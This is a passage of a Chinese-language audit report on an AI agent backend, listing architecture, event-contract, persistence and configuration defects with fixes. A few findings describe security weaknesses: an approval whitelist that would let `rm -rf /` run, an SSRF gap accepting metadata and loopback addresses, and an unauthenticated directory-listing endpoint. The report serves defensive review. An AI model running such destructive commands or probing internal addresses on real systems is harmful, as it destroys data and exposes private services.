- **位置**: `backend/src/application/services/agent_loop_context.py:20, 21, 190, 195, 260` 等 6 个文件
- **验证状态**: ✅ confirmed
- **事实**: 穷举 grep `from src.infrastructure` 于 `backend/src/application` → **19 条 import，分布在 6 个文件**：`agent_loop_context.py` 5 处（LangChainAdapter、build_default_pipeline、AgentWorkflowBuilder、error_handlers、ToolRegistry）、`agent_loop_runner.py:227`（tool_execute_node）、`history_loader.py:17`（LangChainAdapter）、`tools/sub_agent_runtime.py:15-22` 6 处、`team/execution.py:32, 285-288` 5 处、`dtos/approval_dto.py:5`。规约自身的反例出现在代码中：`.qoder/rules/ddd-governance.md:43` 把 `from src.infrastructure.tools.registry import ToolRegistry` 列为 ❌，而 `agent_loop_context.py:260` 正是这句。`python-backend.md:65` 明确"应用层只能导入领域层"。这些站点无一使用接口替代。
- **修复**: 为 ToolRegistry/Pipeline/MessageBus/WorkflowBuilder 定义 domain 接口，经 `dependencies.py` 注入实现；移除 application 内对 `src.infrastructure` 的直接 import（含 lazy import）。

#### H-F2 两份 AgentState 定义漂移，测试套件认证了运行时不存在的行为
- **位置**: `backend/src/domain/aggregates/agent/agent_state.py:9-77` vs `backend/src/domain/agent_loop/state.py:26-92`
- **验证状态**: ✅ confirmed
- **事实**: aggregates 版 30 字段，含 `pending_confirmation`（:39），`messages` 用 langgraph `add_messages`（:5,:17），`tool_results`（:36）是**无 reducer** 的普通 Dict。`agent_loop/state.py` 29 字段、缺 `pending_confirmation`，声明 `_merge_messages = left + right`（:8-14）与 `_merge_tool_results`（:17-23）并应用于 :34/:53。运行时只有 aggregates 版被使用：`workflow_builder.py:14` 导入 + `:37 StateGraph(AgentState)`（全仓唯一 StateGraph 调用），所有节点/路由/压缩策略也导入它。grep 确认 `agent_loop/state.py` 的 AgentState 与两个 reducer 在 `src/` 中**零消费者**，仅 `agent_loop/__init__.py:3` 再导出。
- **关键后果（验证结论）**: `tests/unit/domain/aggregates/agent/test_tool_results_merge.py:3` 从**死模块**导入 `_merge_tool_results`，其 `test_accumulates_across_multiple_turns`（:41-56）断言跨轮累积；而运行时 `tool_execute_node.py:344/382` 每次调用新建 `structured_results` 并返回 `{'tool_results': ...}`，**无 reducer 的 LastValue channel 会替换它** → 累积从不发生。测试套件认证了生产图不具备的行为。另外死副本缺少确认/审批流依赖的 `pending_confirmation`。
- **修复**: 删除 `agent_loop/state.py`（或改为 aggregates 版的 re-export shim），把 reducer 测试重定向到实际构图使用的状态类。

#### H-F3 系统提示词的工具清单与 `bind_tools` 的有效工具集不一致
- **位置**: `backend/src/application/services/agent_loop_context.py:139-148 vs 163-171, 246-248` + `backend/src/application/services/system_prompt_builder.py:72-74, 90`
- **验证状态**: ✅ confirmed
- **事实**: 执行顺序已核实——Step B 在 `:139` 构建提示词**早于** Step D 在 `:163` 构建有效注册表；Step E `:171 _build_llm(model, effective_tool_registry, ...)` → `:246-248 bind_tools(...)` 用**过滤后**注册表，`graph_config['tool_registry']`（:207）同样是过滤后的。提示词路径用构造期注入的**全量**注册表：`system_prompt_builder.py:90` 收到未过滤的 `tool_registry`，`:72-74 get_tool_defs()` → `prompt_assemble_service.py:87-92` Layer 5 `# Available Tools`。过滤分叉已核实：`:262-285` team leader 只保留 6 个工具，member 排除 3 个；`:287-296` 子 Agent 经 `SUB_AGENT_EXCLUDED_TOOLS = {session_spawn, task_create, task_update}`（`sub_agent_orchestrator.py:15-19`）。`dependencies.py:158-183` 自动注册全部内置工具，故 `shell` 与 `session_spawn` **确实在 Layer 5 列表中**却不在 leader 绑定的 6 个里。无覆盖机制：`system_prompt_builder.py:121-122` 对 team_mode 原样返回提示词；`:124-132` 把子 Agent 提示词构建为 `parent_system_prompt + instructions`，而 `session_spawn.py:229` 传 `parent_state.get('system_prompt','')` → **子 Agent 逐字继承父的完整 Layer 5 清单**。
- **影响（置信度高）**: leader/member/子 Agent 的提示词声明了它们无法调用的工具，模型据此发起调用会得到 tool-not-found 错误。主 Agent 不受影响（`:288` 原样返回注册表）。
- **修复**: 把 Step D 提前到 Step B 之前并把 `effective_tool_registry` 传给 `SystemPromptBuilder`；或让 `SystemPromptBuilder.build` 接受 `tool_registry` 参数而非依赖构造期实例。补测试：leader 模式下断言 `# Available Tools` 只含 `LEADER_ALLOWED_TOOLS`。

---

## Medium / P2（计划修复）

> 标记说明：`✅` = 由对抗性验证过程确认（多为从 high 降级而来）；`unverified` = 未经独立验证，按 skill 规则原样保留。

### M-1 事件契约与前端渲染（19 条）

| # | 位置 | 事实 | 验证 |
|---|------|------|------|
| 1 | `backend/src/domain/agent_loop/event_types.py:11-67` + `frontend/src/domain/entities/events.ts:264-344` | 后端枚举 32 键，实际只发射 21 个；11 个从不发射（TASK_PAUSED/RESUMED、LOOP_DETECTED、STEP_* 6 个、TEAM_TASK_UPDATED、TEAM_MEMBER_STATUS）。前端 AgentEventMap/SSE_EVENT_TYPES 33 键，多出后端不存在的 `stuck:detected`（events.ts:280,325）→ 前端为其注册监听器却永远收不到 | unverified（跨 agent 双向确认） |
| 2 | `frontend/src/application/services/useChat.ts:741-833` + `TaskPanel.tsx:14-19` | 前端注册 5 个 `step:*` handler 驱动步骤进度，后端零发射点；`running` 状态只能由 `step:started`/`step:parallel_group_started` 产生，`task_update` 路径只能产生 pending/completed/failed → `◉` running 图标是不可达 UI。`step:parallel_group_completed` 连 handler 都没有 | ✅（H15 验证；后果为显示层，不影响面板基本功能） |
| 3 | `backend/src/application/services/task_completion_service.py:362-369` + `frontend/.../ToolCallGroup.tsx:47` | 未匹配到结果的 tool_call 无条件写 `toolStatus="success"` → 从未执行的工具被计入"完成"。真实场景：clarify 结果被刻意排除（:114-119）、被优先级过滤丢弃的调用、末轮预算耗尽时未执行的调用。**部分推翻**：真正执行且失败的工具保留 `error`，故"失败工具显示为完成"不成立 | ✅ |
| 4 | `frontend/src/domain/entities/events.ts:105-108` + `backend/.../context_compact_node.py:103-123` | `context:compacting` 后端发 9 个字段，前端类型只声明 2 个且**无任何 handler**；`eventStream.ts:146-154` 对无 handler 的事件静默 no-op → 上下文压缩这一用户可见状态变化完全无 UI 反馈 | unverified |
| 5 | `frontend/src/application/services/useChat.ts:849-853` + `backend/.../session_spawn.py:210-214` | `sub_agent:started` 的 `step_id` 前端读取但后端从不发送 → `MessageBubble.tsx:175-179` 的 `Plan {stepId}` 永远退化为 'Sub-agent'；反向：后端发的 `parent_task_id` 前端未声明也不读 | unverified |
| 6 | `backend/.../task_completion_service.py:248-265` + `backend/src/presentation/routes/sessions.py:50-66` | 同一 SessionMessage 有两条手写序列化路径（SSE 与 REST），**都不含 `meta`**，而前端 `session.ts:58` 的 `meta` 承载 isSubAgent/stepId/title，是子 Agent 分组与标题的唯一来源 → 刷新后从 REST 恢复的消息一律丢失子 Agent 标记 | unverified |
| 7 | `frontend/src/domain/entities/session.ts:67-72` + `tool_execute_node.py:77-81` + `task_completion_service.py:97-100` | tool_calls 元素在实时流用 `input`、持久化用 `args`，迫使前端同时声明两个语义重复的可选字段并在 `ToolCallCard.tsx:47` 用 `input \|\| args` 兜底 | unverified |
| 8 | `frontend/src/application/services/useChat.ts:138-157` + `backend/.../task_update.py:39` | 后端 `VALID_STATUSES` 含 `in_progress`，前端只识别 completed/failed，其余保留原状态 → 步骤永不显示 running（与 #2 叠加） | unverified |
| 9 | `frontend/src/application/services/useChat.ts:124-127` + `backend/.../task_create.py:27-31,104-112` | `execution_order` 前端读取但后端从不发送；`TaskProgress.executionOrder` 声明后无任何渲染消费者 | unverified |
| 10 | `backend/.../task_completion_service.py:346-351` | 空 `tool_call_id` 被 `_build_segments` 跳过（记 warning 后 continue），但 `all_tool_calls`（:96-108）不做 id 校验仍包含它 → 刷新前后同一消息渲染的工具数量不一致 | unverified |
| 11 | `backend/.../llm_call_node.py:196-208` + `frontend/.../useChat.ts:461-468` | `llm:complete` 的 `fullText`/`toolCalls`/`turn` 后端发送但前端从不读取（`useAgentService.ts:56-58` 是空函数体）→ 多轮长回复下显著带宽浪费 | unverified |
| 12 | `backend/.../middleware/confirmation.py:78-99` + `frontend/.../useChat.ts:437-458` | `tool:confirmation_required` 的 `command`/`workingDir`/`options` 前端不读取，确认卡改从 `toolInput` 反查命令（`MessageTimeline.tsx:149`）→ 参数键不叫 command 时显示空命令，workingDir 完全不展示 | unverified |
| 13 | `backend/.../tool_execute_node.py:105-116` + `frontend/.../useChat.ts:422-432` | `tool:result` 的 `metadata` 在消息持久化侧被丢弃（`ToolResultInfo.metadata` 声明后从不赋值）→ 刷新后 task_update 进度信息全部丢失 | unverified |
| 14 | `frontend/src/domain/entities/task.ts:7-17` + `backend/.../base_node.py:209-215,238` | AgentPhase 两侧不对齐：前端有后端永不产生的 `loop_correcting`/`stuck_recovering`/`paused`；后端实际写入的 `awaiting_confirmation`/`context_overflow`/`error` 不在前端联合类型中。`useChat.ts:690` 用 `as AgentPhase` 强制断言绕过检查；`ChatHeader.tsx:9-19` PHASE_LABELS 还缺 `paused`。`design/8_communication-protocol.md:200-210` 声明的阶段名是 `tool_approval`，与后端 `awaiting_confirmation` 也不一致 | unverified（跨 agent 双向确认） |
| 15 | `frontend/src/application/services/useChat.ts:222,296-300,471-532` | `subStreamsRef` 是死 slot：声明后全文件无 `.set()` 调用，`finalizeSubAgentMessage` 中的 `get()` 恒为 undefined（子 Agent 事件实际经 ProxyEventEmitter 合并进父流） | unverified |
| 16 | `frontend/src/application/services/useChat.ts:45,838-845` + `presentation/pages/AgentSessionPage.tsx:60-69` | `onMessageSaved` 回调声明后调用方从未接线（页面传了 6 个回调但没有它），两处依赖数组仍列着这个恒为 undefined 的值；`:842` 用 `savedMsg` 整体替换依赖 id 命中，id 不匹配时留下永久 `status:'streaming'` 的空气泡 | unverified |
| 17 | `frontend/src/application/services/useChat.ts:653,656-668` | `restoreActiveStream` 调用 `bindStreamEvents` 但依赖数组缺它本身 → 陈旧闭包；刷新恢复/手动重放可能绑定过时的事件处理器（`:1088` 有 eslint-disable） | unverified |
| 18 | `backend/src/domain/agent_loop/event_utils.py:4-6` + `backend/src/application/dtos/event_dto.py:12-14` + `frontend/.../eventStream.ts:139-144` | 事件名冒号/连字符双向**全量盲替换**，含连字符的内部事件名往返后不可还原；`events.ts:304-308` 的注释断言"仅替换第一个冒号"，与后端实现不符（误导后续维护者） | unverified |
| 19 | `frontend/src/presentation/components/chat/ToolTimeline.ts:26` + `ToolsEditor.tsx:15-22` | `SPECIAL_TOOL_NAMES` 含 `plan`/`plan_execute`/`plan_update` 三个后端工具注册表中不存在的键（后端 15 个工具无 plan 系列）→ 死代码；`CATEGORY_LABELS` 的 `plan: '任务规划'` 永不命中，掩盖"多步骤计划能力未实现"的事实（与 #1 的 STEP_* 未发射相互印证） | unverified |

### M-2 上下文压缩与 token 估算（5 条）

| # | 位置 | 事实 | 验证 |
|---|------|------|------|
| 20 | `backend/src/application/services/agent_loop_context.py:328-330` + `backend/src/domain/agent_loop/token_utils.py:60-62` + `backend/pyproject.toml:20` | 初始估算用 `count_tokens(str(msg))`（消息对象 repr，含类名/id/additional_kwargs 噪声），后续所有估算用 `render_message(msg)` → 首轮 baseline 前后不可比。计费规则中文 1.5 tokens/字、其他 0.25，系统性高估约 1.5-2.5 倍，使 40%/60% 水位在中文会话中提前触发。`tiktoken` 声明为运行时依赖但**全 src 从未 import** → 给人"tokenizer 精确"的错觉 | unverified（跨 agent 双向确认） |
| 21 | `backend/src/infrastructure/agent/nodes/context_compact_node.py:64, 98-99` | `context:compacting` 的 `beforeTokens` 用无 baseline 的全量估算、`afterTokens` 用 baseline 感知的增量估算 → 口径不同，压缩效果指标不可信，可能显示"压缩后反而变大"。`docs/langgraph-workflow.md:76` 声明的 `summaryLength` 字段实现中不存在 | unverified |
| 22 | `backend/src/application/services/task_completion_service.py:88-108, 114-145, 193-194` | `tool_calls` 从 messages 提取、`tool_results` 从跨轮累积的字典提取（永不随压缩裁剪）→ 压缩删除 AIMessage 后两者集合不一致，前端 `ToolTimeline.ts:90-98` 把未消费的结果追加到末尾形成孤立卡片 | unverified |
| 23 | `backend/src/infrastructure/agent/prompt_context_impl.py:55-60` | system prompt 超预算时返回只含 system_msg 的数组，静默丢弃全部会话历史，仅记 warning。**可达性低于指控**：预算是 `max_context_tokens*0.25`（默认 32k tokens ≈ 128KB ASCII），典型 11 层提示词远低于此；且当前用户消息仍被追加（`history_loader.py:91-92`），agent 是"无历史"而非"无上下文"作答 | ✅（降级） |
| 24 | `backend/src/infrastructure/agent/prompt_context_impl.py:123-142` | 更易触发的同类缺陷：`truncate_history` 在最近一个 MessageGroup 单独超预算时返回 `[]`，**全量历史静默丢弃且只有 info 级日志、无 warning** | ✅（验证过程发现） |

### M-3 工具执行与确认（3 条）

| # | 位置 | 事实 | 验证 |
|---|------|------|------|
| 25 | `backend/src/infrastructure/agent/nodes/tool_execute_node.py:86, 105-116, 281, 308-316` | 命中确认闸门的工具在 `_execute_single_tool` 中被无条件当失败并发射 `tool:result(status=error)`，确认判定发生在其后（:281）→ 等待审批的工具在 UI 上先显示 error；deny 分支（:308-316）不经过 `_execute_single_tool`，**完全不发射 tool:result** → 用户拒绝后卡片状态不再更新 | unverified |
| 26 | `backend/src/infrastructure/tools/confirmation/store.py:53-67` + `register/middleware/confirmation.py:66-70` | `allow_all` 白名单键为裸 `session_id` + category 集合，**无 TTL、无过期、无 per-task 作用域、无撤销 API**，docstring 明确存活至进程重启。中间件查询用 `parent_session_id`，而子 Agent 用父 session_id 创建（`session_spawn.py:190-197`）→ 一次"全部允许"永久授权该会话内该类别的所有后续危险命令（含 `rm -rf /`），跨全部后续子 Agent。**修正**：团队成员用独立键 `team-{parent_task_id}-member-{agent_id}`（`team_tools.py:163`），不共享白名单——它们的处境更糟（见 C-2 的零中间件） | ✅ |
| 27 | `backend/src/infrastructure/tools/builtin/team_tools.py:322-324` | 残留窄问题（原指控主体被推翻，见附录）：`status==FAILED` 单一判定会把"任务不存在"报为成功（`No result`），以及 FAILED 写库本身失败时残留的 RUNNING 任务报为 `Result:\nNone` | ✅ |

### M-4 子 Agent 与团队编排（6 条）

| # | 位置 | 事实 | 验证 |
|---|------|------|------|
| 28 | `backend/.../team_tools.py:262-264` vs `backend/.../agent_loop_context.py:276-281` vs `backend/src/domain/agent_loop/sub_agent_orchestrator.py:15-19` | 工具排除策略三套注册表不一致：team_tools 排除 6 个键，AgentLoopContext 只排除 3 个，SubAgentOrchestrator 排除 3 个（另一组）。`A\B = {session_spawn, task_create, task_update}` → **最终生效的是 3 个版本**，member 实际拿到 session_spawn/task_create/task_update，可递归派生子 Agent 并污染任务表 | unverified |
| 29 | `backend/src/infrastructure/tools/builtin/session_spawn.py:163, 190-203, 237-253` | 子 Agent 派生非持久、非幂等：`sub_task_id` 每次调用是新随机 UUID，无 `runtime.json`/父 `index.json`/`pending_sub_agents`（grep 全 src 无命中），父任务只是 await 内存 asyncio 任务并硬编码 `max_wait = 300` → 重启后重新派生会为同一工作创建第二个子任务。与已提交的 durable-sub-agent-recovery 设计直接矛盾 | unverified |
| 30 | `backend/src/application/services/agent_loop_runner.py:212-222` | 恢复路径还丢失 `skill_ids` 与 `team_mode`/`team_context` → 恢复后的任务静默失去技能与团队角色（这是 H-B8 中**在主任务路径上真实生效**的部分）。`is_sub_agent`/`parent_task_id` 其实已在快照中持久化（`state_groups.py:145-155`）但从不读回 → 存在廉价修复路径 | ✅ |
| 31 | `backend/src/domain/agent_loop/sub_agent_orchestrator.py:58-117` | `build_sub_agent_initial_state` 声明构建完整初始状态但**零调用方**，且返回的 21 个键缺 AgentState 的 9 个字段（全部上下文管理字段 + `pending_confirmation`）→ 一旦被启用，写 `pending_confirmation` 会因未声明 channel 抛 `InvalidUpdateError` | unverified |
| 32 | `backend/src/domain/agent_loop/sub_agent_launcher.py:7-29` | `ISubAgentLauncher` 声明完整 launch 契约但全库无任何实现类与实例化；`tool_execute_node.py:169` docstring 声称 config 含 `sub_agent_launcher`，而 `agent_loop_context.py:201-229` 的 25 个 configurable 键中没有它 → 声明的抽象从未执行 | unverified |
| 33 | `backend/src/domain/agent_loop/event_publisher.py:8-22` + `task_completion_service.py:230-243` + `send_message.py:186-192` | `IEventPublisher` 在所有装配点均未注入（`dependencies.py:253-258, 275-286`、`sub_agent_runtime.py:82-114`、`team/execution.py:302-306`、`team_tools.py:250-254`），全库无具体实现，`publish_all` 只出现在接口定义 → TaskCreated/TaskCompleted/TaskFailed/SessionStarted 四个领域事件分支永远走 falsy 短路。另：`IEventEmitter`（SSE）与 `IEventPublisher`（领域事件）两套机制职责边界模糊，`send_message.py:62,64` 同时持有两者并分别发射 | unverified |

### M-5 持久化、恢复与存储（12 条）

| # | 位置 | 事实 | 验证 |
|---|------|------|------|
| 34 | `backend/src/application/services/agent_loop_runner.py:158-161, 177-188` | 取消与失败路径不写终态快照，磁盘最新快照仍是 `resume_status='running'` 的陈旧状态，违反设计文档 :37 的要求。**当前为潜在缺陷**：`resume_status` 只被写、从不被读（`resume_from_snapshot:201-210` 完全忽略它），故今天无可观测错误；一旦加入 H-B1 式启动扫描并信任该标记就会成为真实危害 | ✅（降级） |
| 35 | `backend/src/infrastructure/repositories/sqlite_session_message_repo.py:66-72` + `backend/src/application/services/history_loader.py:106-108, 133-135, 151-153` | `order_by(created_at.asc()).limit(limit)` → `limit=100` 返回**最旧** 100 条。会话超过 100 条持久化消息后，最新轮次永不加载，agent 丢失近期上下文却保留陈旧历史。**只在超过阈值后显现** | ✅（降级） |
| 36 | `backend/src/domain/services/checkpoint_serializer.py:27-38` | `deserialize_agent_state` 无 try/except，且 grep 确认全 src 无 `schema_version` → schema 演进不可恢复。`read_latest_checkpoint` 的兜底只捕获 OSError/JSONDecodeError（`session_file_storage.py:131-137`），故"能解析为 JSON 但 `messages_from_dict` 失败"的快照**不会**回退到更早快照。**指控的磁盘证据已过期**：现存样本 mtime 为 2026-08-08（改造前），当前 writer（:114-120）已输出全部 5 个键，旧样本实际能正常反序列化 | ✅（降级） |
| 37 | `backend/src/application/services/session_file_storage.py:128-137` | `read_latest_checkpoint` 按文件名反向字典序选最新 → `turn_1000.json` 排在 `turn_999.json` 之前，恢复会加载更旧状态并重执行已完成轮次（`SendMessageDTO` 限 500，但 `TaskManagementUseCase.create`/`CreateTaskDTO` 无上界）。另：全无 TTL/清理语义，删除会话只删 DB 行不删存储树 | unverified |
| 38 | `backend/src/application/services/session_file_storage.py:121-127, 161-165` | `write_checkpoint` 无 try/finally，`json.dump` 中途抛错会永久留下 `.json.tmp`（全仓无清理路径）；`write_tool_result_file` 与 `meta.json` 用普通非原子写 → 设计声称的"临时文件 + fsync + replace"协议在同一存储内应用不一致 | unverified |
| 39 | `backend/src/application/services/session_file_storage.py:77-78` | `read_events` 逐行 `json.loads` 无保护，而 `append_event` 写入不 flush/fsync 也非原子替换 → 崩溃留下的单行截断会**永久破坏该任务的整个重放**（JSONDecodeError 逃逸 SSE 生成器）。与 `read_latest_checkpoint` 的有保护实现不对称 | unverified |
| 40 | `backend/src/infrastructure/agent/persist_state_node.py:16-27` | 图内快照写入无 try/except（对比 `agent_loop_runner.py:284` 的 `_save_checkpoint` 吞错并记日志）；`serialize_agent_state`/`json.dump` 对 `tool_results` metadata 或 `pending_confirmation` 中任何不可序列化值都会抛错，而该节点位于 `tool_execute → persist_state` 边上 → **持久化问题升级为整个任务失败** | unverified |
| 41 | `backend/src/application/agent_loop/stream_event.py:236, 31-33` | `get_events_after` 用裸 `int(last_event_id)` 转换客户端提供的 Last-Event-ID → 畸形头会在 SSE 生成器内抛 ValueError 而非回退全量重放；`_chunk_buffers` 最多持有 `chunk_flush_size-1` 个 LLM_CHUNK，只在非 chunk 事件到达时才 flush → 崩溃丢失尾部 chunk；`remove_task_dir` 有文档说明是防泄漏但**零调用方** → `_task_dirs`/`_sequences`/`_locks`/`_chunk_buffers` 无界增长 | unverified |
| 42 | `backend/src/infrastructure/database/session.py:158-165` | 轻量迁移助手在表缺失时静默 no-op（schema 问题被报告为成功）；`init_db()` 每次启动无条件 DROP 遗留 `sse_events` 表（不可逆）；`_ensure_column` 只覆盖 skills/session_messages，**tasks 表无迁移路径** → 任何新的 resume 相关列（如 durable sub-agent recovery 需要的 `is_sub_agent`/`parent_task_id`）在既有数据库上无升级路径 | unverified |
| 43 | `backend/src/presentation/app.py:110` + `backend/src/application/services/session_file_storage.py:23` + `backend/src/presentation/dependencies.py:69` | `SessionFileStorage` 被独立实例化 3 次，`base_path` 默认 `"storage/sessions"` 是 **cwd 相对路径**，而 SQLite 路径绝对锚定到 backend/（`database/session.py:11`，注释明确"避免相对路径因工作目录不同导致多处生成 db 文件"）→ 任何 cwd 不是 backend/ 的启动方式（IDE 运行配置、从仓库根跑 uvicorn）会把快照/事件写到与 DB 不同的树。该类 bug 的直接证据已存在：仓库根有一个 **0 字节的 `app.db`**，而 `backend/app.db` 是 231 MB | unverified |
| 44 | `backend/src/domain/agent_loop/agent_state.py:38-43, 49` + `backend/src/domain/aggregates/agent/state_groups.py:3, 34, 133` | `state_groups` 四个 dataclass 只覆盖 25/30 个字段，文件头声称 32 个；`pending_confirmation` 无任何访问器（节点只能裸写字典键）；`ControlFields.from_state` 与 `TaskFields.from_state` 零调用方；`user_message`/`task_start_message_count`/`last_executed_tool_call_ids`/`is_complete` 四个字段**只写不读**，却在每个 checkpoint 中反复落盘 → 纯开销与误导性契约（暗示存在无人执行的重放/去重保证） | unverified（跨 agent 双向确认） |
| 45 | `openspec/changes/session-process-state-to-files/specs/checkpoint-resume/spec.md:3` + 同目录 `tasks.md` | 活跃（未归档）的 openspec change 断言 6 条代码未实现的 ADDED Requirements，tasks.md 58 项中 15 项未勾选（含全部 resume 项）。`FileBackedSaver`/`save_checkpoint_node`/`checkpointer.json`/`resume_meta.json`/`GraphResumeManager` 只存在于文档（grep 全 src 无命中）；`persist_state_node` 位于 `tool_execute` 之后而非 spec 要求的 `context_compact` 与 `llm_call` 之间；`meta.json` 只含 session_id/task_id/created_at 而非要求的 agent_id/model/workspace/max_turns → **spec 读起来像在描述已交付行为** | unverified |

### M-6 配置与 LLM 适配（13 条）

| # | 位置 | 事实 | 验证 |
|---|------|------|------|
| 46 | `backend/src/infrastructure/llm/config.py:36-42` + `backend/src/infrastructure/llm/model_factory.py:56` | `LLM_DEFAULT_TEMPERATURE`/`LLM_DEFAULT_TIMEOUT`/`LLM_DEFAULT_MAX_RETRIES` 在 Settings 与 `.env`/`.env.example` 中都声明，但全仓 grep 显示**从不被读取**；`create_chat_model` 硬编码 `temperature=0.7` 且从不把 timeout/max_retries 传入 LLMConfig → 运维改 `.env` 无效。冲突默认值：temperature 0.7 在 3 处定义；`LLM_DEFAULT_TIMEOUT=60` vs `llm_call_node.py:132` 与 TimeoutErrorHandler 的 300s | unverified |
| 47 | `backend/src/infrastructure/llm/config.py:41` + `backend/.env.example:35` | 双向配置面漂移：`LLM_DEFAULT_MAX_TOKENS`（默认 100000）被 model_factory 读取但不在 `.env`/`.env.example`；`TAVILY_SEARCH_DEPTH` 在 `.env.example` 与设计文档中但**从不被读取**（`web_search.py` 只读 SEARCH_PROVIDER/TAVILY_API_KEY/TAVILY_INCLUDE_ANSWER）；`ollama_base_url` 默认 `http://localhost:11434` 对前端宣传的 provider 是生产不安全默认值 | unverified |
| 48 | `backend/src/infrastructure/llm/model_factory.py:46` + `providers/registry.py:32` + `presentation/dependencies.py:116` + `session_spawn.py:184` | 三个分叉的 LLMSettings 来源：`get_llm_settings()` 是 `@lru_cache` 单例并注入 runner/use-cases；`create_chat_model` 每次调用新建 `LLMSettings()`；`ProviderRegistry.get_instance()` 一次性快照第三个实例并交给适配器取 API key/base_url → 运行时环境变更只生效于一半配置 | unverified |
| 49 | `backend/src/infrastructure/llm/providers/anthropic_provider.py:29` + `providers/openai_provider.py:135` | 适配器应用 LLMConfig 字段不一致：Anthropic **从不传 `config.timeout`** → Anthropic 调用完全没有客户端超时（OpenAI 兼容的有）；`_create_deepseek_model` 忽略 `config.thinking_budget`，只发 `{'thinking': {'type':'enabled'}}` → `LLM_DEFAULT_THINKING_BUDGET` 对 DeepSeek 无效 | unverified |
| 50 | `backend/src/presentation/routes/llm_config.py:14-23` + `frontend/src/presentation/pages/AgentPage.tsx:50` | `GET /api/llm/providers` 声明了 settings 依赖却从不使用，返回全部 8 个枚举 provider 及其模型清单**不论是否配置了 API key** → 前端提供调用时必然失败的 provider。DTO 无 `is_configured`/`default` 标志；前端错误兜底列表只有 2 个 provider（openai+anthropic）与后端 8 个分叉 → 请求成功与否会得到两个不同的 provider 面 | unverified |
| 51 | `backend/src/application/services/system_prompt_builder.py:86-92` | Layer 9 Environment 段由硬编码字面量组装：`{"platform": "darwin", "timezone": "Asia/Shanghai"}` → 后端跑在 Linux 容器或其他 locale 时，每个提示词都声称错误事实，agent 会基于假事实推理路径/shell/日期，且无配置项可覆盖 | unverified |
| 52 | `backend/src/domain/agent_loop/llm_config.py:10-37` + `backend/src/infrastructure/llm/providers/openai_provider.py:44-52, 157-177` | `LLMProvider` 枚举 8 键，`LLM_PROVIDER_MODELS` 7 键（缺 AZURE_OPENAI）；`SUPPORTED_PROVIDERS` 7 键（含 AZURE_OPENAI）但 `_get_base_url` 只有 6 键、`_get_api_key` 只有 5 键 → AZURE_OPENAI 被声明为受支持却解析不到端点与密钥，`ChatOpenAI(**kwargs)` 静默退化为默认 openai.com + 环境 OPENAI_API_KEY。`providers/registry.py:68-70 list_available_providers()` 直接返回枚举全量（8 个），与实际注册的适配器（2 个）不一致 | unverified |
| 53 | `backend/src/domain/agent_loop/token_utils.py:13-23` + `llm_config.py:24-37` | 模型上下文窗口表（7 条：gemini-3-pro 2M、gpt-5.5/gpt-5.4/claude-opus-4.7/4.6/qwen3/deepseek-v4 1M）与可选模型表（21 个模型）用**子串匹配**（:38-42），交叉核算结果：21 个模型中只有 `deepseek-v4-pro`/`deepseek-v4-flash` 解析为 1M，**19/21（90%）静默返回 128_000**，回退处无任何日志。**三条反证（故降级）**：`token_utils.py:12` 明确声明"项目策略默认值，不作为供应商规格真值"；`tests/unit/domain/services/test_token_utils.py:29` 刻意把 `('gpt-4', 128_000)` 参数化为**期望值**，回退是被断言的契约；128_000 是保守默认（恰好等于 gpt-4o 真实窗口）。真正可行动的是缺失的回退告警与陈旧的模型目录 | ✅（降级） |
| 54 | `backend/src/infrastructure/llm/cost_tracker.py:8` vs `providers/openai_provider.py:15` | LLM 定价表在两处维护且键集不一致（cost_tracker 含 claude-3-* 无 deepseek/qwen/glm；provider 含 groq/deepseek/qwen/glm 无 anthropic），重叠项重复 → 改价需改两处，cost_tracker 对多数模型静默计价 0 | unverified |
| 55 | `backend/.env` | 明文真实密钥存在于磁盘：DEEPSEEK_API_KEY 与 TAVILY_API_KEY 为真实（非占位）值，其余为 `sk-xxx` 占位。**已核实未被 git 跟踪**（`git ls-files` 无匹配），但静态未加密、无轮换机制。修复建议中的启动检查（生产环境仍匹配占位模式则拒绝启动）值得实施 | unverified |
| 56 | `backend/src/infrastructure/llm/callback.py:119-122, 152` + `backend/src/presentation/app.py:59-68` | LLMCallLogger 以 INFO 级把完整 messages（system prompt、用户原文、全部工具结果含文件内容）与 `invocation_params` 序列化写入 `logs/llm-call.log`；handler 是普通 `logging.FileHandler`（**非** RotatingFileHandler）无体积上限；无关闭开关（`LLM_LOG_DIR` 只改目录，`model_factory.py:89` 无条件挂载）。实测 `logs/llm-call.log` 6.2 MB / 173 行且持续增长。**两条修正（故降级）**：日志中**无任何凭据**（三个日志文件 grep `api_key` 均 0 命中）；`logs/` 与 `.env` 均被 `.gitignore` 覆盖（`git check-ignore` 已验证），意外提交被阻止 → 属本机磁盘暴露而非泄露 | ✅（降级） |
| 57 | `backend/src/infrastructure/tools/builtin/web_fetch.py:48-68, 132-133` | 只校验 URL 可解析、netloc 非空、scheme 为 http/https → 无私有/回环/链路本地/CGNAT 检查、无 DNS 重绑定防护、无端口限制，`169.254.169.254`/`localhost:11434`/RFC1918 全部接受；抓取内容返回进 LLM transcript → 非盲 SSRF。**修正（故降级）**：`follow_redirects` 从未传入，httpx 0.28.1 默认为 False → 302 到内网**不会**被跟随，重定向绕过不可用；本机无云元数据服务；能力被 H-E1/C-2 支配。注意 `localhost:11434` 是配置的合法依赖（OLLAMA_BASE_URL），一刀切阻断回环会破坏既有功能 | ✅（降级） |
| 58 | `backend/src/presentation/routes/teams.py:254-288` | **验证过程新发现**：`GET /api/teams/{team_id}/workspace-files?path=<anything>` 对原始 query 参数执行 `os.scandir(path)`，无鉴权 → 任意目录列举，无需 LLM 参与即可由客户端直接控制路径。另 `application/team/dto.py:29` 的 `workspace` 无 `min_length`，传 `""` 会完全禁用团队运行的文件边界 | ✅（验证过程发现） |

### M-7 架构、重复与代码质量（21 条）

| # | 位置 | 事实 | 验证 |
|---|------|------|------|
| 59 | `backend/src/domain/aggregates/agent/agent_state.py:5,12` + `agent_loop/agent_routing.py:8` + `agent_loop/llm_provider.py:10` + `domain/services/checkpoint_serializer.py:9` + `agent_loop/sub_agent_orchestrator.py:87` | 领域层 5 处框架依赖（langgraph `add_messages`/`END`、langchain `BaseChatModel`/`message_to_dict`/函数内 lazy import），全部已核实非 shim。**加重证据**：`agent_state.py:12` 自称"纯数据结构定义，无框架依赖，符合 DDD 领域层规范"而 :5 就 import langgraph → **可证的虚假自述**；兄弟文件 `agent_loop/state.py:11-13` 明确写在库策略"Domain layer must not depend on infrastructure frameworks"。**降级理由**：`.qoder/rules/ddd-governance.md` §1.1 只列举跨层禁止项，未明确禁止 domain 中出现第三方框架类型 → 违反的是代码自身的在库声明而非成文规则；无运行时影响 | ✅（降级） |
